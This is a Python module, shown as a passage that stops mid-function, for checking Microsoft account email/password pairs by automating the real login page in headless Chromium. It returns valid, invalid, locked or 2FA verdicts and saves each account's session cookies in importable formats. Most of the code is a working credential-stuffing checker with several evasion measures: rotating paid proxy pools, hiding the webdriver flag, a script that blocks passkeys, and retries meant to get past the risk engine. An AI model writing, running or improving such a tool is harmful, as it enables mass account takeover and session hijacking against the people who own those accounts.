"""ms_web.py
==========
Microsoft account check by DRIVING THE REAL LOGIN PAGE in headless Chromium,
with a live trace of every step, a proxy-health gate, and capture of the
resulting session.

WHY THIS EXISTS
---------------
Basic auth for personal Microsoft IMAP is gone, so `LOGIN user pass` on
outlook.office365.com answers "Basic authentication is disabled" for an account
with no app password. ms_oauth.py covers XOAUTH2. This module covers the other
route: the web sign-in the user actually performs, read back as a verdict and as
a reusable session.

PASSKEY BLOCKING - WHY IT IS AN API SHIM AND NOT A CLICK
-------------------------------------------------------
The page offers a passkey as the FIRST factor and paints
"Signing in with your passkey... / Verifying ...". Behind that text it awaits
navigator.credentials.get(), and a headless Chromium has no platform
authenticator to answer it, so the promise NEVER SETTLES. The password input is
not in the DOM until it does. Clicking the "Use your password" span therefore
races a promise that never resolves - which is exactly what the first live run
showed: two of three accounts never produced a field.

So the block happens before any page script runs, with an init script that:

  * makes PublicKeyCredential.isUserVerifyingPlatformAuthenticatorAvailable()
    resolve to false, so Microsoft does not offer the passkey at all;
  * makes isConditionalMediationAvailable() resolve to false;
  * makes navigator.credentials.get() and .create() reject at once with
    NotAllowedError, so a passkey attempt that does fire falls through in
    milliseconds instead of hanging.

The span click is kept as a second layer, and the "Sign in another way" route as
a third. None of them is load-bearing on its own any more.

PASSKEY FAILURE IS A RECOVERABLE PAGE, NOT A REJECTION
-----------------------------------------------------
When the shim rejects credentials.get() on an account that HAS a passkey,
Microsoft paints "We couldn't sign you in ... with a passkey" with a "Try again"
button. That page carries the words "try again", and `_BADPW` used to match it -
so a passkey account was read as a wrong password, retried, and confirmed
invalid. "try again" is out of `_BADPW`; the page has its own group,
`_PASSKEY_ERR`, and `_settle` returns a `passkey` token that `_login_once`
recovers from by clicking "Sign in another way" and re-entering the password.
Bounded to PASSKEY_RECOVER tries, then handed to the mailbox proof.

MODE
----
  block    shim on, no authenticator  - password only (default)
  passkey  shim off, CDP virtual authenticator registered - a WebAuthn call
           answers or fails fast instead of hanging

VERDICT CONTRACT
----------------
  valid     password accepted AND the mailbox opened, with a marker, held
  invalid   password rejected on TWO independent attempts, or no such account
  locked    locked / suspended / blocked / unusual activity
  twofa     password accepted, a REAL second factor is demanded
  error     transport, timeout, browser or proxy - not an account fact

A password submit alone is never proof. Every non-rejected outcome goes on to
open the mailbox, and only that is allowed to return `valid`.

THE MAILBOX PROOF IS A DOM PROOF
--------------------------------
"the url contains outlook.live.com" is not proof: OWA serves the shell at that
url before a client-side bounce. The mailbox now has to show a marker
(`[data-app-section="MailList"]`, `#folderPaneHeaderBar`, ...) AND hold it for
MAIL_STABLE seconds AND stay off every login host. A bounce at any point fails.

LOGIN HOSTS
-----------
login.live.com, login.microsoft.com and login.microsoftonline.com all appear in
a real sign-in - the passkey screens are served from login.microsoft.com. They
are one tuple, `_LOGIN_HOSTS`, so "still on a login host" means the same thing
everywhere.

ONE-SHOT RETRY ON A REJECTION
-----------------------------
A web sign-in can be refused for reasons that are not the password: a form POST
that lost its React state, or the risk engine answering a bot-looking session.
A single refusal is therefore not a verdict. `login()` runs the whole flow
again on a fresh page load once, and only a second refusal returns `invalid`.
The detail says which attempt decided it.

"HELP US PROTECT YOUR ACCOUNT" IS NOT 2FA
-----------------------------------------
It is a recovery nudge shown AFTER a correct password, and the mailbox opens
straight through it. It has its own bucket now instead of being folded into the
real second-factor table, which is what produced the self-contradictory
"second factor required / mailbox opened" line. The account.live.com
"Is your security info still accurate?" screen is the same nudge.

KEY COOKIES
-----------
`__Host-MSAAUTH` is the current auth token and `amsc` the MSAL artifact. The old
`MSPAuth` is largely retired. The key export is ordered session-first and
`MUID`/`buid` - device ids, not session - come last, so the key COUNT means
something.

PROXY HEALTH GATE
-----------------
`pool_health()` probes the pool over TCP and `gate_pool()` turns that into a
pass/block. A pool with nothing alive, or alive below a floor, blocks the run -
because a run through a dead pool reports `error` for every account and proves
nothing about a single password. No proxies at all is a pass: that is direct.

WEBSHARE
--------
A WEBSHARE key is an API TOKEN, not a user:pass pair. `webshare_pull()` mirrors
app.py block 077 fetch_ws(): the proxy list endpoint is paginated under
`Authorization: Token <key>` and the address/port/username/password come back as
JSON, composed here into the one shape the rest of this module dials. Oxylabs
secrets are already literal lines and need no pull.

TRACE
-----
`login()` takes a `trace(level, msg)` callback and calls it at every step, every
selector match, every escape attempt, every URL change and every decision. The
caller decides where that goes. Nothing is traced into this module.

INSPECTOR (DEBUG MODE)
----------------------
`inspect_one()` runs one account with a recorder attached and writes a bundle
next to the trace: console + pageerror + requestfailed, a network log, DOM
snapshots, a click map of every visible control with a CSS path and a box, an
overlay screenshot per checkpoint, script/style/iframe inventory, resource
timings and storage keys. `zip_bundle()` packs it. `click` replays a click by
map index or selector and re-captures. It is the headless equivalent of the
Elements / Console / Network / Sources / Resources panes, and it is off unless
asked for.
"""

from __future__ import annotations

import io
import json
import os
import re
import socket
import subprocess
import sys
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor

try:
    from playwright.sync_api import sync_playwright
except Exception:                                    # pragma: no cover
    sync_playwright = None

try:
    import requests
except Exception:                                    # pragma: no cover
    requests = None

MS_LOGIN_URL = "https://login.live.com/"
MS_MAIL_URL = "https://outlook.live.com/mail/0/"

WEBSHARE_API = "https://proxy.webshare.io/api/v2/proxy/list/"

# Live ids as served today. The old i0116/i0118/idSIButton9 trio is gone from
# the fluent build, so the legacy ids are trailing fallbacks only.
SEL_EMAIL = ("#usernameEntry", "input[name='loginfmt']", "input[type='email']")
SEL_PASSWORD = ("#passwordEntry", "input[name='passwd']", "input[type='password']")
SEL_SUBMIT = ("button[type='submit'][data-testid='primaryButton']",
              "#idSIButton9", "button[type='submit']")

PASSKEY_ESCAPES = (r"use your password", r"use my password",
                   r"sign in another way", r"other ways to sign in",
                   r"try another way", r"more options")

# Injected before any page script. See the module docstring.
BLOCK_PASSKEY_JS = r"""
(() => {
  try {
    if (navigator.credentials) {
      const kill = () => Promise.reject(
        new DOMException('passkey blocked', 'NotAllowedError'));
      navigator.credentials.get = kill;
      navigator.credentials.create = kill;
    }
  } catch (e) {}
  try {
    if (window.PublicKeyCredential) {
      PublicKeyCredential.isUserVerifyingPlatformAuthenticatorAvailable =
        () => Promise.resolve(false);
      PublicKeyCredential.isConditionalMediationAvailable =
        () => Promise.resolve(false);
    }
  } catch (e) {}
})();
"""

# Session-carrying cookies only, in the order they are worth reading.
# __Host-MSAAUTH and amsc are the live ones; MUID/buid are device ids and last.
KEY_COOKIE_ORDER = (
    "__Host-MSAAUTH", "ESTSAUTHPERSISTENT", "ESTSAUTH", "amsc",
    "x-ms-RefreshTokenCredential", "MSPAuth", "MSPProf", "MSPSecAuth", "WLSSC",
    "RPSSecAuth", "PPAuth", "FedAuth", "ESTSAUTHLIGHT", "ANON", "MSPOK",
    "MSPRequ", "IPT", "esctx", "stsservicecookie", "OParams", "RPSMaybe",
    "buid", "MUID",
)
KEY_COOKIE_NAMES = frozenset(KEY_COOKIE_ORDER)

# Cookies that only exist after a real authentication.
AUTH_COOKIE_NAMES = frozenset({
    "__Host-MSAAUTH", "amsc", "ESTSAUTHPERSISTENT", "ESTSAUTH",
    "x-ms-RefreshTokenCredential",
})

# Proxy gate floors. 1 alive is the hard minimum; the fraction stops a run from
# starting on a pool that is 95% dead and will spend its whole budget rotating.
GATE_MIN_ALIVE = 1
GATE_MIN_FRACTION = 0.15
GATE_PROBE_TIMEOUT = 6.0
GATE_PROBE_THREADS = 16

# How many independent sign-in attempts before a rejection is called invalid.
ATTEMPTS = 2
# How many passkey-failure recoveries inside ONE attempt.
PASSKEY_RECOVER = 2
# How long the in-flight sign-in POST is given before the mailbox is opened
# anyway, instead of burning the whole settle budget on it.
POST_SRF_GRACE = 8.0
# How long a mailbox marker has to hold before the session is called proven.
MAIL_STABLE = 2.5

_NOACCT = ("couldn't find an account", "doesn't exist", "no account",
           "not a valid", "isn't registered")
_LOCK = ("locked", "suspended", "blocked", "unusual activity",
         "we've noticed some unusual", "temporarily blocked")
# A REAL second factor. "help us protect your account" is deliberately NOT here.
_2FA = ("approve sign in", "approve the sign-in", "enter code", "enter the code",
        "verification code", "verify your email", "send a code to",
        "we sent a code", "we'll send a code", "send code", "almost there",
        "already have a code", "already received a code", "two-step", "two step",
        "authenticator", "verify your identity")
# A post-password recovery nudge. The mailbox opens straight through it.
_NUDGE = ("help us protect your account", "add a phone", "keep your account secure",
          "add recovery", "protect your account", "security info")
# A password rejection. "try again" is NOT here - the passkey error page says it.
_BADPW = ("that password is incorrect", "account or password is incorrect",
          "your account or password is incorrect", "incorrect", "doesn't match",
          "wrong password")
# A passkey state: offered, awaiting, or failed. Recoverable, not terminal.
_PASSKEY = ("signing in with your passkey", "verifying", "use your passkey",
            "sign in in another way", "sign in another way", "passkey",
            "face, fingerprint", "security key", "couldn't sign you in",
            "couldn't sign in")
# The subset that means the passkey ATTEMPT failed and a password route exists.
_PASSKEY_ERR = ("couldn't sign you in", "couldn't sign in", "with your passkey",
                "face, fingerprint")
_SUCCESS_HOSTS = ("outlook.live.com", "outlook.office365.com",
                  "account.microsoft.com", "outlook.office.com")
# Every host a sign-in can be sitting on. The passkey screens come from
# login.microsoft.com, so this is not just login.live.com.
_LOGIN_HOSTS = ("login.live.com", "login.microsoft.com",
                "login.microsoftonline.com")

_LOCK_IO = threading.Lock()


# --------------------------------------------------------------------- helpers
def available():
    return sync_playwright is not None


def chromium_ready(install=True):
    """(ready, note). Installs Chromium once into the Playwright cache."""
    if sync_playwright is None:
        return False, "playwright is not installed (pip install playwright)"
    root = os.path.expanduser(os.path.join("~", ".cache", "ms-playwright"))
    try:
        have = os.path.isdir(root) and any(
            d.startswith("chromium") for d in os.listdir(root))
    except Exception:
        have = False
    if have:
        return True, "chromium present"
    if not install:
        return False, "chromium not installed yet"
    try:
        subprocess.run([sys.executable, "-m", "playwright", "install", "chromium"],
                       check=False, capture_output=True, timeout=600)
    except Exception as exc:
        return False, "chromium install failed: %s" % exc
    try:
        have = any(d.startswith("chromium") for d in os.listdir(root))
    except Exception:
        have = False
    return (have, "chromium installed" if have else "chromium install did not land")


def parse_proxy(line):
    """'host:port', 'user:pass@host:port' or a full URL -> Playwright proxy dict."""
    raw = (line or "").strip()
    if not raw or raw.startswith("#"):
        return None
    scheme = "http://"
    for pre in ("http://", "https://", "socks5://", "socks4://"):
        if raw.lower().startswith(pre):
            scheme, raw = pre, raw[len(pre):]
            break
    user = pw = ""
    if "@" in raw:
        cred, raw = raw.rsplit("@", 1)
        if ":" in cred:
            user, pw = cred.split(":", 1)
        else:
            user = cred
    if not raw or ":" not in raw:
        return None
    host, _, port = raw.rpartition(":")
    if not host or not port.isdigit():
        return None
    conf = {"server": scheme + host + ":" + port}
    if user:
        conf["username"] = user
    if pw:
        conf["password"] = pw
    return conf


def clean_proxies(lines):
    """(usable, rejected) from raw lines."""
    good, bad = [], []
    for line in lines or []:
        if not (line or "").strip():
            continue
        if parse_proxy(line) is None:
            bad.append(line.strip())
        else:
            good.append(line.strip())
    return good, bad


def probe_proxies(lines, timeout=GATE_PROBE_TIMEOUT, threads=GATE_PROBE_THREADS):
    """TCP reachability per proxy, in parallel. [(line, ok, note)] in order.

    TCP only, no browser and no CONNECT: this is a liveness screen, not a
    credential test. A node that accepts TCP can still 407 - that is the app's
    job, not this one's.
    """
    items = list(lines or [])
    if not items:
        return []
    rows = [None] * len(items)

    def one(i):
        line = items[i]
        conf = parse_proxy(line)
        if conf is None:
            rows[i] = (line, False, "does not parse")
            return
        hostport = conf["server"].split("://", 1)[-1]
        host, _, port = hostport.rpartition(":")
        started = time.time()
        try:
            with socket.create_connection((host, int(port)), timeout=timeout):
                rows[i] = (line, True, "tcp ok in %.0f ms"
                           % ((time.time() - started) * 1000))
        except Exception as exc:
            rows[i] = (line, False, "%s: %s" % (type(exc).__name__, exc))

    with ThreadPoolExecutor(max_workers=max(1, min(int(threads or 8), 40))) as ex:
        list(ex.map(one, range(len(items))))
    return [r for r in rows if r]


def pool_health(lines, timeout=GATE_PROBE_TIMEOUT, threads=GATE_PROBE_THREADS):
    """{total, alive, dead, fraction, rows} for a pool."""
    rows = probe_proxies(lines, timeout, threads)
    total = len(rows)
    alive = sum(1 for r in rows if r[1])
    return {"total": total, "alive": alive, "dead": total - alive,
            "fraction": (alive / float(total)) if total else 0.0, "rows": rows}


def gate_pool(health, min_alive=GATE_MIN_ALIVE, min_fraction=GATE_MIN_FRACTION):
    """(ok, code, message). code: direct | dead | thin | ok."""
    total = int((health or {}).get("total") or 0)
    alive = int((health or {}).get("alive") or 0)
    if total == 0:
        return True, "direct", "no proxies - the run uses your own IP"
    if alive == 0:
        return False, "dead", "0 of %d proxies reachable - every account would " \
                              "come back as an error" % total
    floor = max(1, int(min_alive or 1))
    if alive < floor:
        return False, "thin", "only %d of %d reachable, floor is %d" % (alive, total, floor)
    frac = alive / float(total)
    if frac < float(min_fraction or 0):
        return False, "thin", "%d of %d reachable (%.0f%%), floor is %.0f%%" % (
            alive, total, frac * 100.0, float(min_fraction or 0) * 100.0)
    return True, "ok", "%d of %d reachable (%.0f%%)" % (alive, total, frac * 100.0)


def webshare_pull(keys, max_pages=20, page_size=250, timeout=8.0):
    """Proxy lines for every Webshare API key. (lines, notes).

    Mirrors app.py block 077 fetch_ws() exactly: `mode=direct`, paginated, capped
    at 20 pages, `Authorization: Token <key>`, stopping on the first non-200 or
    when the page is short. A key is a TOKEN here, not a user:pass pair - the
    endpoint returns the credential and it is composed into user:pass@ip:port.

    Listing only. Nothing is validated; the gate and the browser do that.
    """
    if requests is None:
        return [], ["requests is not installed"]
    out, notes = [], []
    for idx, key in enumerate([k.strip() for k in (keys or []) if k.strip()]):
        got = 0
        page = 1
        while page <= max_pages:
            try:
                resp = requests.get(
                    WEBSHARE_API,
                    params={"mode": "direct", "page": page, "page_size": page_size},
                    headers={"Authorization": "Token " + key},
                    timeout=timeout)
            except Exception as exc:
                notes.append("key #%d page %d: %s" % (idx + 1, page,
                                                      type(exc).__name__))
                break
            if resp.status_code != 200:
                notes.append("key #%d answered HTTP %d" % (idx + 1, resp.status_code))
                break
            try:
                data = resp.json() or {}
            except Exception:
                notes.append("key #%d returned non-JSON" % (idx + 1))
                break
            results = data.get("results") or []
            for item in results:
                ip = item.get("proxy_address")
                port = item.get("port")
                user = item.get("username")
                pwd = item.get("password")
                if not ip or not port:
                    continue
                out.append(("%s:%s@%s:%s" % (user, pwd, ip, port))
                           if user and pwd else ("%s:%s" % (ip, port)))
                got += 1
            if not data.get("next") or len(results) < page_size:
                break
            page += 1
        notes.append("key #%d: %d line(s)" % (idx + 1, got))
    return list(dict.fromkeys(out)), notes


def _slug(email):
    return re.sub(r"[^A-Za-z0-9@._-]+", "_", str(email or ""))[:80] or "acct"


def _same_site(value):
    v = str(value or "").lower()
    return {"lax": "lax", "strict": "strict", "none": "no_restriction"}.get(
        v, "unspecified")


def to_cookie_editor(cookies):
    out = []
    for c in cookies or []:
        dom = str(c.get("domain") or "")
        try:
            exp = float(c.get("expires"))
        except Exception:
            exp = -1.0
        out.append({
            "domain": dom,
            "expirationDate": exp if exp > 0 else -1,
            "hostOnly": not dom.startswith("."),
            "httpOnly": bool(c.get("httpOnly")),
            "name": str(c.get("name") or ""),
            "path": str(c.get("path") or "/"),
            "sameSite": _same_site(c.get("sameSite")),
            "secure": bool(c.get("secure")),
            "session": exp <= 0,
            "storeId": "0",
            "value": str(c.get("value") or ""),
        })
    return out


def to_netscape(cookies):
    lines = ["# Netscape HTTP Cookie File"]
    for c in to_cookie_editor(cookies):
        lines.append("\t".join([
            c["domain"], "FALSE" if c["hostOnly"] else "TRUE", c["path"],
            "TRUE" if c["secure"] else "FALSE",
            str(int(c["expirationDate"]) if c["expirationDate"] > 0 else 0),
            c["name"], c["value"]]))
    return "\n".join(lines) + "\n"


def key_cookies(cookies):
    """Session-carrying cookies, in KEY_COOKIE_ORDER.

    Ordered and de-duplicated by name, so the count in the UI means "session
    material", not "one device id".
    """
    picked = {}
    for c in cookies or []:
        name = c.get("name")
        if name in KEY_COOKIE_NAMES and name not in picked:
            picked[name] = c
    return [picked[n] for n in KEY_COOKIE_ORDER if n in picked]


def save_session(cookies, state, email, out_dir):
    if not out_dir:
        return {}
    slug = _slug(email)
    try:
        os.makedirs(out_dir, exist_ok=True)
    except Exception:
        return {}
    written = {}
    try:
        p = os.path.join(out_dir, slug + "_cookie_editor.json")
        with open(p, "w", encoding="utf-8") as fh:
            json.dump(to_cookie_editor(cookies), fh, indent=2)
        written["cookie_editor"] = p
        p = os.path.join(out_dir, slug + "_cookies.txt")
        with open(p, "w", encoding="utf-8") as fh:
            fh.write(to_netscape(cookies))
        written["netscape"] = p
        p = os.path.join(out_dir, slug + "_key_cookies.json")
        with open(p, "w", encoding="utf-8") as fh:
            json.dump(to_cookie_editor(key_cookies(cookies)), fh, indent=2)
        written["key_only"] = p
        if state:
            p = os.path.join(out_dir, slug + "_storage_state.json")
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(state, fh, indent=2)
            written["storage_state"] = p
    except Exception:
        pass
    return written


def append_trace(path, line):
    """Append one trace line to a file. Never raises."""
    if not path:
        return
    try:
        with _LOCK_IO:
            folder = os.path.dirname(path)
            if folder:
                os.makedirs(folder, exist_ok=True)
            with open(path, "a", encoding="utf-8") as fh:
                fh.write(line + "\n")
    except Exception:
        pass


def datetime_stamp():
    return time.strftime("%H:%M:%S") + ".%03d" % int((time.time() % 1000) / 1000.0)


# --------------------------------------------------------------------- browser
def _launch(playwright, proxy=None):
    args = ["--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled"]
    kw = {"headless": True, "args": args}
    if proxy:
        kw["proxy"] = proxy
    return playwright.chromium.launch(**kw)


def _context(browser, mode="block"):
    """A fresh context. `mode` is 'block' (shim) or 'passkey' (authenticator)."""
    ctx = browser.new_context(
        viewport={"width": 1366, "height": 820},
        user_agent=("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/121.0.0.0 Safari/537.36"),
        locale="en-US",
        timezone_id="America/Los_Angeles",
    )
    try:
        ctx.add_init_script(
            "Object.defineProperty(navigator,'webdriver',{get:()=>undefined});")
    except Exception:
        pass
    if mode != "passkey":
        try:
            ctx.add_init_script(BLOCK_PASSKEY_JS)
        except Exception:
            pass
    return ctx


def _virtual_authenticator(ctx, page):
    try:
        cdp = ctx.new_cdp_session(page)
        cdp.send("WebAuthn.enable", {})
        cdp.send("WebAuthn.addVirtualAuthenticator", {"options": {
            "protocol": "ctap2", "transport": "internal",
            "hasResidentKey": True, "hasUserVerification": True,
            "isUserVerified": True, "automaticPresenceSimulation": True}})
        return True
    except Exception:
        return False


def _visible(page, selectors, timeout):
    for sel in selectors:
        try:
            page.wait_for_selector(sel, timeout=timeout, state="visible")
            return sel
        except Exception:
            continue
    return None


def _password_visible(page):
    for sel in SEL_PASSWORD:
        try:
            loc = page.locator(sel).first
            if loc.count() and loc.is_visible():
                return sel
        except Exception:
            continue
    return None


def _on_login_host(url):
    u = str(url or "").lower()
    return any(h in u for h in _LOGIN_HOSTS)


def _click_escape(page, t, budget_ms=1500):
    """Click the first escape hatch on screen. Returns the pattern or None."""
    for pattern in PASSKEY_ESCAPES:
        try:
            loc = page.get_by_role("button", name=re.compile(pattern, re.I)).first
            if not loc.count():
                continue
            t("CLICK", "escape visible: %r" % pattern)
            try:
                loc.click(timeout=budget_ms)
            except Exception:
                loc.click(timeout=budget_ms, force=True)
            t("CLICK", "escape clicked: %r" % pattern)
            return pattern
        except Exception as exc:
            t("DOM", "escape %r not clickable: %s" % (pattern, type(exc).__name__))
            continue
    return None


def _body(page):
    try:
        return (page.inner_text("body") or "").lower()
    except Exception:
        return ""


def _fill(page, selector, value, t):
    try:
        page.fill(selector, value)
        return True
    except Exception as exc:
        t("WARN", "fill failed on %s (%s), retrying forced"
          % (selector, type(exc).__name__))
    try:
        page.fill(selector, value, force=True)
        return True
    except Exception as exc:
        t("WARN", "forced fill failed: %s" % type(exc).__name__)
    try:
        page.eval_on_selector(
            selector,
            "el => { el.value = %s; el.dispatchEvent(new Event('input',{bubbles:true}));"
            " el.dispatchEvent(new Event('change',{bubbles:true})); }"
            % json.dumps(value))
        return True
    except Exception as exc:
        t("BAD", "js fill failed: %s" % type(exc).__name__)
        return False


def _submit(page, t, field=None):
    """Press the submit control, or Enter on the field. True when one landed."""
    for sel in SEL_SUBMIT:
        try:
            page.click(sel, timeout=5000)
            t("CLICK", "password submitted via %s" % sel)
            return True
        except Exception:
            continue
    if field:
        try:
            page.press(field, "Enter")
            t("CLICK", "password submitted via Enter")
            return True
        except Exception:
            pass
    return False


def _wait_password(page, t, budget=25.0):
    """Wait for a visible password field, taking every escape on the way."""
    end = time.time() + budget
    clicked = 0
    while time.time() < end:
        sel = _password_visible(page)
        if sel:
            t("DOM", "password field visible: %s" % sel)
            return True
        url = (page.url or "").lower()
        if any(h in url for h in _SUCCESS_HOSTS) and not _on_login_host(url):
            t("NAV", "left the login host without a password field")
            return False
        body = _body(page)
        if any(sig in body for sig in _PASSKEY):
            t("WARN", "passkey screen present")
            _probe(page, "passkey-screen", shot=False)
        if clicked < 10:
            if _click_escape(page, t):
                clicked += 1
                time.sleep(1.0)
                continue
            if "passkey" in body or "verifying" in body:
                for sel2 in SEL_SUBMIT:
                    try:
                        page.click(sel2, timeout=1500)
                        t("CLICK", "re-pressed submit on the passkey screen")
                        break
                    except Exception:
                        continue
        time.sleep(0.6)
    t("BAD", "no password field inside %.0fs" % budget)
    return False


def _settle(page, t, budget=30.0):
    """Poll after the password submit until something terminal is on screen.

    Returns a TOKEN, not a verdict:
      left | kmsi | no-account | locked | 2fa | nudge | bad-password |
      passkey | post-srf | timeout

    `passkey` is RECOVERABLE and is handed back to the caller to retry the
    password. `post-srf` is the sign-in POST still in flight - it gets
    POST_SRF_GRACE and then the mailbox proof instead of the whole budget.
    """
    end = time.time() + budget
    srf_since = None
    while time.time() < end:
        url = (page.url or "").lower()
        body = _body(page)
        if any(h in url for h in _SUCCESS_HOSTS) and not _on_login_host(url):
            t("NAV", "left the login host: %s" % page.url)
            return "left"
        if "stay signed in" in body:
            t("DOM", "stay-signed-in prompt")
            return "kmsi"
        for token, group in (("no-account", _NOACCT), ("locked", _LOCK),
                             ("2fa", _2FA), ("passkey", _PASSKEY_ERR),
                             ("nudge", _NUDGE), ("bad-password", _BADPW)):
            hit = next((s for s in group if s in body), None)
            if hit:
                t("DOM", "signal: %s (%r)" % (token, hit))
                _probe(page, "signal-%s" % token, shot=True)
                return token
        if "post.srf" in url:
            if srf_since is None:
                srf_since = time.time()
                t("NAV", "sign-in POST in flight (post.srf)")
            elif (time.time() - srf_since) > POST_SRF_GRACE:
                t("WARN", "post.srf still in flight after %.0fs - proving on the "
                          "mailbox instead" % POST_SRF_GRACE)
                return "post-srf"
        else:
            srf_since = None
        time.sleep(0.8)
    t("WARN", "settle budget exhausted on %s" % page.url)
    return "timeout"


def _read_outcome(page, t):
    url = (page.url or "").lower()
    body = _body(page)

    if "stay signed in" in body:
        return "valid", "password accepted (stay-signed-in shown)"
    if any(h in url for h in _SUCCESS_HOSTS) and not _on_login_host(url):
        return "valid", "password accepted, left the login host"
    for sig in _NOACCT:
        if sig in body:
            return "invalid", "no such account"
    for sig in _LOCK:
        if sig in body:
            return "locked", "locked, suspended or blocked"
    for sig in _2FA:
        if sig in body:
            return "twofa", "second factor demanded"
    # Before _BADPW, and before _NUDGE: the passkey page carries "try again".
    for sig in _PASSKEY_ERR:
        if sig in body:
            return "passkey", "passkey attempt failed, password route exists"
    for sig in _NUDGE:
        if sig in body:
            return "nudge", "password accepted, recovery nudge shown"
    for sig in _BADPW:
        if sig in body:
            return "invalid", "password rejected"
    if "proofs" in url or "identity" in url or "fido" in url:
        return "twofa", "second factor demanded (url)"
    return "unknown", "unrecognised page: %s" % (page.url or "?")


# The mailbox is proven on its DOM, not on its URL: OWA serves the shell at
# outlook.live.com before any client-side bounce.
_MAIL_MARKERS = ('[data-app-section="MailList"]', "#folderPaneHeaderBar",
                 'button[aria-label="New mail"]', 'button[title="New mail"]',
                 '[data-automationid="MailList"]')
_MAIL_WORDS = ("inbox", "new mail", "folders")


def _mail_marker(page):
    for sel in _MAIL_MARKERS:
        try:
            loc = page.locator(sel).first
            if loc.count() and loc.is_visible():
                return sel
        except Exception:
            continue
    body = _body(page)
    for word in _MAIL_WORDS:
        if word in body:
            return "text:%s" % word
    return None


def _has_auth_cookie(ctx):
    try:
        names = {c.get("name") for c in ctx.cookies()}
    except Exception:
        return False
    return bool(names & AUTH_COOKIE_NAMES)


def _confirm_mailbox(page, t, budget=30.0):
    """Open the mailbox and prove the session on its DOM. (ok, detail)."""
    t("NAV", "opening the mailbox to prove the session")
    _probe(page, "mailbox-open", shot=False)
    try:
        page.goto(MS_MAIL_URL, wait_until="domcontentloaded", timeout=45000)
    except Exception as exc:
        return False, "mailbox navigation failed: %s" % exc
    end = time.time() + budget
    stable_since = None
    while time.time() < end:
        url = (page.url or "").lower()
        if _on_login_host(url):
            t("BAD", "bounced back to sign-in")
            _probe(page, "mailbox-bounce", shot=True)
            return False, "bounced back to sign-in"
        if _password_visible(page):
            t("BAD", "password field on the mailbox URL")
            _probe(page, "mailbox-password", shot=True)
            return False, "bounced back to a password field"
        if any(h in url for h in _SUCCESS_HOSTS):
            mark = _mail_marker(page)
            if mark:
                if stable_since is None:
                    stable_since = time.time()
                    t("DOM", "mailbox marker: %s" % mark)
                elif (time.time() - stable_since) >= MAIL_STABLE:
                    try:
                        ctx = page.context
                    except Exception:
                        ctx = None
                    if ctx is not None and not _has_auth_cookie(ctx):
                        t("WARN", "mailbox drew but carries no auth cookie")
                    t("OK", "mailbox proven (%s, held %.1fs)" % (mark, MAIL_STABLE))
                    _probe(page, "mailbox-proven", shot=True)
                    return True, "mailbox opened (%s)" % mark
            else:
                stable_since = None
        time.sleep(0.5)
    t("WARN", "mailbox did not settle")
    _probe(page, "mailbox-timeout", shot=True)
    return False, "mailbox did not load"


# --------------------------------------------------------------------- the flow
def _login_once(page, email, password, mode, t):
    """One full sign-in. Returns (status, detail). Never raises."""
    t("STEP", "mode=%s" % mode)
    try:
        page.goto(MS_LOGIN_URL, wait_until="domcontentloaded", timeout=45000)
    except Exception as exc:
        t("BAD", "login page unreachable: %s" % exc)
        return "error", "could not open the login page: %s" % exc
    t("NAV", "at %s" % page.url)
    _probe(page, "landing", shot=True)

    if mode == "passkey":
        ok = _virtual_authenticator(page.context, page)
        t("STEP", "virtual authenticator: %s" % ("registered" if ok else "FAILED"))

    email_sel = _visible(page, SEL_EMAIL, 20000)
    if not email_sel:
        body = _body(page)
        t("WARN", "no email field; url=%s" % page.url)
        if any(sig in body for sig in _NOACCT):
            return "invalid", "no such account"
        if any(sig in body for sig in _PASSKEY):
            t("WARN", "passkey screen before any input")
            if not _wait_password(page, t, 15):
                return "twofa", "passkey screen, no password field"
            email_sel = None
        else:
            return "error", "email field never appeared"
    if email_sel:
        t("DOM", "email field: %s" % email_sel)
        if not _fill(page, email_sel, email, t):
            return "error", "could not fill the address"
        t("STEP", "address filled")
        _probe(page, "address-filled", shot=True)

        took = None
        for _ in range(2):
            took = _click_escape(page, t, 1500)
            if took:
                break
            time.sleep(0.4)
        if took:
            t("STEP", "passkey skipped by link")
            if not _wait_password(page, t, 6):
                t("WARN", "link did not land on a password field, pressing Next")
                for sel in SEL_SUBMIT:
                    try:
                        page.click(sel, timeout=4000)
                        t("CLICK", "next pressed after the link")
                        break
                    except Exception:
                        continue
        else:
            t("STEP", "no escape link on this page, pressing Next")
            for sel in SEL_SUBMIT:
                try:
                    page.click(sel, timeout=5000)
                    t("CLICK", "next pressed")
                    break
                except Exception:
                    continue
        _probe(page, "after-next", shot=True)

    if not _wait_password(page, t, 30):
        body = _body(page)
        if any(sig in body for sig in _NOACCT):
            return "invalid", "no such account"
        if any(sig in body for sig in _PASSKEY):
            return "twofa", "passkey screen would not release a password field"
        if any(h in (page.url or "").lower() for h in _SUCCESS_HOSTS):
            return "valid", "already signed in"
        return "error", "password field never appeared"

    pw_sel = _password_visible(page)
    if not pw_sel:
        return "error", "password field vanished before it could be filled"
    if not _fill(page, pw_sel, password, t):
        return "error", "could not fill the password"
    t("STEP", "password filled")
    _probe(page, "password-filled", shot=True)

    if not _submit(page, t, pw_sel):
        return "error", "could not submit the password"
    _probe(page, "submitted", shot=True)

    # The passkey page can land AFTER the submit. It is recoverable: take the
    # escape, re-enter the password, bounded.
    token = _settle(page, t, 30)
    recoveries = 0
    while token == "passkey" and recoveries < PASSKEY_RECOVER:
        recoveries += 1
        t("WARN", "passkey page after the submit - recovery %d/%d"
          % (recoveries, PASSKEY_RECOVER))
        if not _click_escape(page, t, 2500):
            t("WARN", "no escape on the passkey page")
            break
        if not _wait_password(page, t, 8):
            t("WARN", "escape did not reach a password field")
            break
        again = _password_visible(page)
        if not again or not _fill(page, again, password, t):
            t("WARN", "could not re-enter the password")
            break
        _probe(page, "passkey-retry-%d" % recoveries, shot=True)
        if not _submit(page, t, again):
            break
        token = _settle(page, t, 30)
    t("STEP", "settled as %s" % token)

    if token == "kmsi":
        for sel in ("#idSIButton9", "button:has-text('Yes')",
                    "button[type='submit'][data-testid='primaryButton']"):
            try:
                page.click(sel, timeout=2500)
                t("CLICK", "stay-signed-in accepted via %s" % sel)
                break
            except Exception:
                continue
        time.sleep(1.5)

    status, detail = _read_outcome(page, t)
    t("STEP", "read as %s (%s)" % (status, detail))
    _probe(page, "outcome-%s" % status, shot=True)

    # EVERY non-rejected outcome is proven on the mailbox. A 2FA read that never
